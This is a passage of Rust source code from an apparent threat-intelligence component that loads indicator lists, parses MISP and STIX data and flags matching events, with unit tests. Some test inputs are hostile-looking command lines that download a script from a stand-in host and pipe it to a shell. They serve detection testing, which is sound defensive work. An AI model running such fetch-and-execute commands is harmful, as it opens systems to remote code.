            if let Err(e) = self.step(now_ms(), &stop) {
                eprintln!("the threat lists could not be brought up to date, which is tried again: {e:#}");
            }
            for _ in 0..120 {
                if stop.load(Relaxed) {
                    return;
                }
                std::thread::sleep(Duration::from_millis(500));
            }
        }
    }
}

fn web(l: &ThreatList) -> bool {
    l.from.contains("://")
}

/// Refuses settings that could never work, before anybody relies on them.
pub fn check(lists: &[ThreatList], ignore: &[String]) -> Result<()> {
    for (i, l) in lists.iter().enumerate() {
        ensure!(!l.name.is_empty() && l.name.len() <= 40 && l.name.chars().all(|c| c.is_ascii_alphanumeric() || " _.-".contains(c)), "each list in 'threats' needs a name of letters and digits, not '{}'", l.name);
        ensure!(!lists[..i].iter().any(|o| o.name == l.name), "two lists in 'threats' are called '{}'", l.name);
        let inside = l.from.starts_with("http://") && crate::model::leads(&l.from) == Some("inside");
        ensure!(!web(l) || l.from.starts_with("https://") || inside, "the threat list '{}' must come from https://. Whoever sits in between could change it otherwise", l.name);
        ensure!(web(l) || Path::new(&l.from).is_absolute(), "'from' of the threat list '{}' must be a web address or a full path", l.name);
        ensure!(["critical", "high", "medium", "low"].contains(&l.level.as_str()), "the level of the threat list '{}' must be critical, high, medium or low", l.name);
        ensure!(l.key_file.is_some() || !l.from.contains("{key}") && l.key_header.is_none(), "the threat list '{}' needs a 'key_file'", l.name);
    }
    for i in ignore {
        ensure!(one(i).is_some(), "'{i}' in 'threats.ignore' is no address, network, domain or fingerprint");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::Value;

    fn all(text: &str, column: usize) -> Vec<One> {
        let mut v = vec![];
        read_list(text.as_bytes(), column, 1_790_000_000_000, &mut |o| v.push(o)).unwrap();
        v
    }
    fn ip(s: &str) -> One {
        net(s).unwrap()
    }
    fn d(s: &str) -> One {
        Domain(s.into())
    }

    #[test]
    fn lists_are_read_in_every_common_form() {
        let sha = "a".repeat(64);
        assert_eq!(all("\u{feff}# c\n; c\n// c\n\n203.0.113.5\r\n203.0.113.0/24 ; SBL1\nEvil.Example. # x\n*.bad.example\n198.51.100.7:8080\n[2001:db8::1]:443\n2001:db8::/48\nnonsense\n1.2\n", 0),
            [ip("203.0.113.5"), ip("203.0.113.0/24"), d("evil.example"), d("bad.example"), ip("198.51.100.7"), ip("2001:db8::1"), ip("2001:db8::/48")]);
        assert_eq!(all("0.0.0.0 bad.example\n127.0.0.1\tworse.example # note\n::1 localhost\n", 0), [d("bad.example"), d("worse.example")], "a hosts file");
        assert_eq!(all("evil[.]example\nhxxps://a[.]example/x\n1[.]2[.]3[.]4\n203.0.113.4-203.0.113.9\n", 0), [d("evil.example"), Url("https://a.example/x".into()), ip("1.2.3.4"), ip("203.0.113.4-203.0.113.9")]);
        let csv = "\"first_seen\",\"dst_ip\",\"port\"\n\"2026-01-01 00:00:00\",\"203.0.113.5\",\"443\"\n\"2026-01-01\",\"x, y\",\"evil.example\"\n";
        assert_eq!(all(csv, 0), [ip("203.0.113.5"), d("evil.example")]);
        assert_eq!(all("source.example,bad.example\n", 2), [d("bad.example")], "a chosen column");
        assert_eq!(all(&format!("{sha}\n{}\nHTTP://Evil.Example:80/A?b=1#c\n", "B".repeat(32)), 0), [Hash(sha.clone()), Hash("b".repeat(32)), Url("http://evil.example/A?b=1".into())]);
        assert_eq!(all("{\"cidr\":\"203.0.113.0/24\",\"sblid\":\"SBL1\"}\n{\"type\":\"metadata\",\"size\":1}\n", 0), [ip("203.0.113.0/24")], "one JSON on each line");
        assert_eq!(all("[\"203.0.113.5\", \"evil.example\"]", 0), [ip("203.0.113.5"), d("evil.example")]);
        assert_eq!(all(r#"{"1": [{"ioc_value": "evil.example", "reference": "https://ok.example/", "tags": ["good.example"]}]}"#, 0), [d("evil.example")]);
        assert!(all("<html><body>410 Gone, see help.example.com</body></html>", 0).is_empty() && all("", 0).is_empty());
        assert!(read_list(b"{\"a\": [", 0, 0, &mut |_| ()).is_err());
        assert!(read_list("[".repeat(100_000).as_bytes(), 0, 0, &mut |_| ()).is_ok(), "no JSON, and no end of the stack");
        assert!(read_list(format!("[ {}", "[".repeat(100_000)).as_bytes(), 0, 0, &mut |_| ()).is_err());
    }

    #[test]
    fn misp_and_stix_say_what_is_meant() {
        let sha = "c".repeat(64);
        let misp = json!({"Event": {"info": "x.example", "Attribute": [
            {"type": "ip-dst", "value": "203.0.113.5", "to_ids": true}, {"type": "ip-dst", "value": "203.0.113.6", "to_ids": false}, {"type": "domain|ip", "value": "evil.example|203.0.113.7", "to_ids": true},
            {"type": "filename|sha256", "value": format!("evil.exe|{sha}"), "to_ids": true}, {"type": "comment", "value": "good.example", "to_ids": true}, {"type": "domain", "value": "old.example", "to_ids": true, "deleted": true}],
            "Object": [{"Attribute": [{"type": "url", "value": "http://evil.example/a", "to_ids": true}]}]}});
        assert_eq!(all(&misp.to_string(), 0), [ip("203.0.113.5"), d("evil.example"), Hash(sha.clone()), Url("http://evil.example/a".into())]);
        let i = |p: &str, more: Value| { let mut v = json!({"type": "indicator", "pattern": p, "external_references": [{"source_name": "x", "url": "https://blog.example/"}]}); v.as_object_mut().unwrap().extend(more.as_object().unwrap().clone()); v };
        let stix = json!({"type": "bundle", "objects": [
            i("[ipv4-addr:value = '203.0.113.5']", json!({})), i("[domain-name:value = 'a.example' OR domain-name:value = 'b.example']", json!({})), i(&format!("[file:hashes.'SHA-256' = '{sha}']"), json!({})),
            i("[ipv4-addr:value ISSUBSET '198.51.100.0/24']", json!({})), i("[domain-name:value = 'c.example' AND url:value = 'http://c.example/']", json!({})), i("[domain-name:value != 'd.example']", json!({})),
            i("[domain-name:value = 'e.example']", json!({"valid_until": "2020-01-01T00:00:00Z"})), i("[domain-name:value = 'f.example']", json!({"revoked": true})), i("[domain-name:value = 'g.example']", json!({"valid_until": "2099-01-01T00:00:00Z"})),
            i("[process:name = 'h.example']", json!({})), {"type": "malware", "name": "i.example"}]});
        assert_eq!(all(&stix.to_string(), 0), [ip("203.0.113.5"), d("a.example"), d("b.example"), Hash(sha), ip("198.51.100.0/24"), d("g.example")]);
    }

    #[test]
    fn a_list_is_not_believed_in_everything() {
        for (s, web, own) in [("203.0.113.5", true, true), ("10.0.0.5", false, true), ("0.0.0.0/0", false, false), ("8.0.0.0/7", false, false), ("8.8.8.8", false, true), ("8.8.0.0/16", false, true), ("127.0.0.1", false, true),
            ("224.0.0.1", false, false), ("::/0", false, false), ("google.com", false, true), ("evil.github.io", true, true), ("github.io", false, true), ("co.uk", false, false), ("evil.co.uk", true, true)] {
            let o = one(s).unwrap();
            assert_eq!((believable(&o, false), believable(&o, true)), (web, own), "{s}");
        }
    }

    fn lists(l: &[&str]) -> Threats {
        let mut t = Threats { names: vec![("a".into(), Level::High)], ..Default::default() };
        l.iter().for_each(|s| t.add(&one(s).unwrap(), 0));
        t.finish()
    }

    #[test]
    fn events_are_compared_with_care() {
        let sha = "a".repeat(64);
        let mut t = lists(&["203.0.113.0/24", "203.0.113.7", "203.0.0.0/16", "2001:db8::/32", "evil.example", &sha, "http://files.example/x.sh"]);
        let hit = |t: &Threats, f: &dyn Fn(&mut Event)| { let mut e = Event { id: "1-1".into(), ..Default::default() }; f(&mut e); t.check(&e).map(|h| (h.title.split(" (").next().unwrap().to_string(), h.level)) };
        let contact = Some(("Contact With A Known Malicious Address".to_string(), Level::High));
        assert_eq!(hit(&t, &|e| e.dst_ip = Some("203.0.200.9".into())), contact, "the wider network counts, too");
        assert_eq!(hit(&t, &|e| e.dst_ip = Some("2001:db8::9".into())), contact);
        assert_eq!(hit(&t, &|e| e.dst_ip = Some("203.1.0.0".into())), None);
        assert_eq!(hit(&t, &|e| { e.dst_ip = Some("203.0.113.5".into()); e.outcome = Some("failure".into()) }).unwrap().1, Level::Medium);
        assert_eq!(hit(&t, &|e| e.domain = Some("Mail.Evil.Example.".into())), contact);
        assert_eq!(hit(&t, &|e| e.domain = Some("notevil.example".into())), None);
        assert_eq!(hit(&t, &|e| e.hash = Some(format!("MD5=1,SHA256={}", "A".repeat(64)))).unwrap().0, "Known Malicious File");
        assert_eq!(hit(&t, &|e| e.cmdline = Some("sh -c 'curl -s http://files.example:80/x.sh|sh'".into())), contact);
        assert_eq!(hit(&t, &|e| e.cmdline = Some("curl http://files.example/other".into())), None, "others on the same machine may be fine");
        assert_eq!(hit(&t, &|e| e.cmdline = Some("wget «https://cdn.evil.example/a»".into())), contact);
        assert_eq!(hit(&t, &|e| drop(e.fields.insert("http".into(), json!({"hostname": "files.example", "url": "/x.sh"})))), contact);
        let from = |e: &mut Event, how: &str| { e.class_uid = CLASS_AUTH; e.src_ip = Some("203.0.113.5".into()); e.outcome = Some(how.into()) };
        assert_eq!(hit(&t, &|e| from(e, "failure")), None, "someone who only knocks is no news");
        assert_eq!(hit(&t, &|e| from(e, "success")).unwrap().0, "Sign-In From A Known Malicious Address");
        assert_eq!(hit(&t, &|e| e.cmdline = Some("curl http://files.example/x.sh".into())), contact);
        t.fine = ["203.0.113.0/28", "ok.evil.example", "files.example"].iter().map(|s| one(s).unwrap()).collect();
        assert_eq!(["203.0.113.5", "203.0.113.99", "x.ok.evil.example", "notok.evil.example", "http://files.example/x.sh"].map(|v| t.look_up(v)), [None, Some("a"), None, Some("a"), None]);
        t.fine.clear();
        assert_eq!((t.look_up("a.evil.example"), t.look_up("203.0.113.9"), t.look_up("good.example"), t.look_up("?")), (Some("a"), Some("a"), None, None));
        assert!(Threats::default().check(&Event { dst_ip: Some("203.0.113.5".into()), ..Default::default() }).is_none());
    }

    #[test]
    fn settings_that_cannot_work_are_refused() {
        let l = |name: &str, from: &str| ThreatList { name: name.into(), from: from.into(), ..Default::default() };
        assert!(check(&[l("a", "https://x.example/{key}")], &[]).is_err(), "no key");
        assert!(check(&[l("a", "http://x.example/")], &[]).is_err() && check(&[l("a", "http://10.0.0.5/x")], &[]).is_ok());
        assert!(check(&[l("a", "x.txt")], &[]).is_err() && check(&[l("", "/x")], &[]).is_err() && check(&[l("a", "/x"), l("a", "/y")], &[]).is_err());
        assert!(check(&[l("a", "/x")], &["10.0.0.0/8".into(), "good.example".into()]).is_ok() && check(&[], &["?".into()]).is_err());
    }

    #[test]
    fn a_list_that_is_not_understood_is_told_from_an_empty_one() {
        for (text, full) in [("", false), ("# nothing today\n\"first_seen\",\"dst_ip\"\n", false), ("{\"data\":[]}", false), ("a b\nc d\ne f\ng h\n", true), (&format!("{{\"x\":\"{}\"}}", "y".repeat(2000)), true)] {
            assert_eq!(says_something(text.as_bytes()), full, "{text}");
        }
    }
}
